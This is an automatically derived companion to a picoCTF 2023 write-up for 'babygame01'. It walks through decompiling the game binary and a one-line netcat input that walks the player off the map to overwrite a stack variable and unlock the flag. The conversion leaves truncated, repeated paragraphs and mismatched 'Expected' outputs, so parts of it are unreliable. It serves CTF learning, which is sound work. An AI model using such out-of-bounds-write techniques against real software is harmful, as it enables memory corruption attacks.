# babygame01

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-545B708679D0FBFC`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2023/Binary_Exploitation/babygame01.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Binary_Exploitation/babygame01.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/345

## Concept

Challenge link: https://learn.cylabacademy.org/library/345

## Objective

Reproduce the documented solution for babygame01 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the file
- Analyse the file (command 2)
- Analyse the file (command 3)

## Tools

netcat, python, checksec, file, ghidra

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/345

**Expected:** Level: Medium
Points: 100
Tags: picoCTF 2023, Binary Exploitation, game
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: PALASH OSWAL

Description:
Get the flag and reach the exit.

Welcome to BabyGame! Navigate around the map and see what you can find!  
The game is available to download here.  

There is no source available, so you'll have to figure your way around the map. 
You can connect with it using `nc saturn.picoctf.net 60968`.
 
Hints:
1. Use 'w','a','s','d' to move around.
2. There may be secret commands to make your life easy.

### analysis: Analyse the file

Let's start by analysing the file with file and checksec Then import the file in Ghidra and analyze it with the default settings. Double-click on the main function to show the decompiled version of it. Note that the flag is only printed if the local variable local_aa4 is set to a non-zero value. Let's also check the move_player function You seem to navigate with the keys 'w', 's', 'a', and 'd' as stated in the first hint. There also seems to be some kind of magic shortcut with the 'p' key as sug

```bash
┌──(kali㉿kali)-[/picoCTF/picoCTF_2023/Binary_Exploitation/babygame01]
└─$ file game
game: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=85fcad170460434c915b5ad675a351a2778e24bb, for GNU/Linux 3.2.0, not stripped

┌──(kali㉿kali)-[/picoCTF/picoCTF_2023/Binary_Exploitation/babygame01]
└─$ checksec --file=game
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH   61 Symbols        No    0               2               game
```

**Expected:** show the decompiled version of it.

### analysis: Analyse the file (command 2)

Let's start by analysing the file with file and checksec Then import the file in Ghidra and analyze it with the default settings. Double-click on the main function to show the decompiled version of it. Note that the flag is only printed if the local variable local_aa4 is set to a non-zero value. Let's also check the move_player function You seem to navigate with the keys 'w', 's', 'a', and 'd' as stated in the first hint. There also seems to be some kind of magic shortcut with the 'p' key as sug

```c
undefined4 main(void)

{
  int iVar1;
  undefined4 uVar2;
  int in_GS_OFFSET;
  int local_aac;
  int local_aa8;
  char local_aa4;
  undefined local_aa0 [2700];
  int local_14;
  undefined *local_10;
  
  local_10 = &stack0x00000004;
  local_14 = *(int *)(in_GS_OFFSET + 0x14);
  init_player(&local_aac);
  init_map(local_aa0,&local_aac);
  print_map(local_aa0,&local_aac);
  signal(2,sigint_handler);
  do {
    do {
      iVar1 = getchar();
      move_player(&local_aac,(int)(char)iVar1,local_aa0);
      print_map(local_aa0,&local_aac);
    } while (local_aac != 0x1d);
  } while (local_aa8 != 0x59);
  puts("You win!");
  if (local_aa4 != '\0') {
    puts("flage");
    win();
    fflush(stdout);
  }
  uVar2 = 0;
  if (local_14 != *(int *)(in_GS_OFFSET + 0x14)) {
    uVar2 = __stack_chk_fail_local();
  }
  return uVar2;
}
```

**Expected:** show the decompiled version of it.

### analysis: Analyse the file (command 3)

Let's start by analysing the file with file and checksec Then import the file in Ghidra and analyze it with the default settings. Double-click on the main function to show the decompiled version of it. Note that the flag is only printed if the local variable local_aa4 is set to a non-zero value. Let's also check the move_player function You seem to navigate with the keys 'w', 's', 'a', and 'd' as stated in the first hint. There also seems to be some kind of magic shortcut with the 'p' key as sug

```c
puts("You win!");
  if (local_aa4 != '\0') {
    puts("flage");
    win();
    fflush(stdout);
  }
```

**Expected:** show the decompiled version of it.

### analysis: Do a test run

Then run the game locally On the map you are the '@' sign and 'X' in the lower right corner is where you should move to. As noted before you can move Up with 'w' Down with 's' To the left with 'a' To the right with 'd' You can move several positions at once. E.g. use 'dddss' to move 3 positions to the right and 2 positions down in one go. With 'p' you move "automatically" to the lover right corner with one command. However, no flag is printed when you use it as the local variable isn't changed y

```bash
┌──(kali㉿kali)-[/picoCTF/picoCTF_2023/Binary_Exploitation/babygame01]
└─$ ./game

Player position: 4 4
End tile position: 29 89
Player has flag: 0
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
....@.....................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
.........................................................................................X
```

**Expected:** Player position: 29 89
Player has flag: 0
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
................................................

### exploitation: Write an exploit

So how can we change the local variable local_aa4 to a non-zero value? Let's look at the allocation of variables again The lower right corner of the map is position 29 89 so the variable local_aa0 of size 2700 bytes ought to be the map. And the local variable we want to change is allocated just before that. What if you can navigate outside of the map and use our '@' sign to change the local_aa4 variable? Looking at the starting position on the map we see that we need to move up 4 times (i.e. 4 *

```c
int iVar1;
  undefined4 uVar2;
  int in_GS_OFFSET;
  int local_aac;
  int local_aa8;
  char local_aa4;
  undefined local_aa0 [2700];
  int local_14;
  undefined *local_10;
```

**Expected:** End tile position: 29 89
Player has flag: 64

### flag_recovery: Get the flag

Finally, let's send our tiny exploit to the server to get the flag For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/picoCTF/picoCTF_2023/Binary_Exploitation/babygame01]
└─$ python -c "print('w'*4 + 'a'*8 + 'p')" | nc saturn.picoctf.net 60968

Player position: 29 89
Player has flag: 46
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
..........................................................................................
.........................................................................................@
You win!
flage
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2023/Binary_Exploitation/babygame01.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Binary_Exploitation/babygame01.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
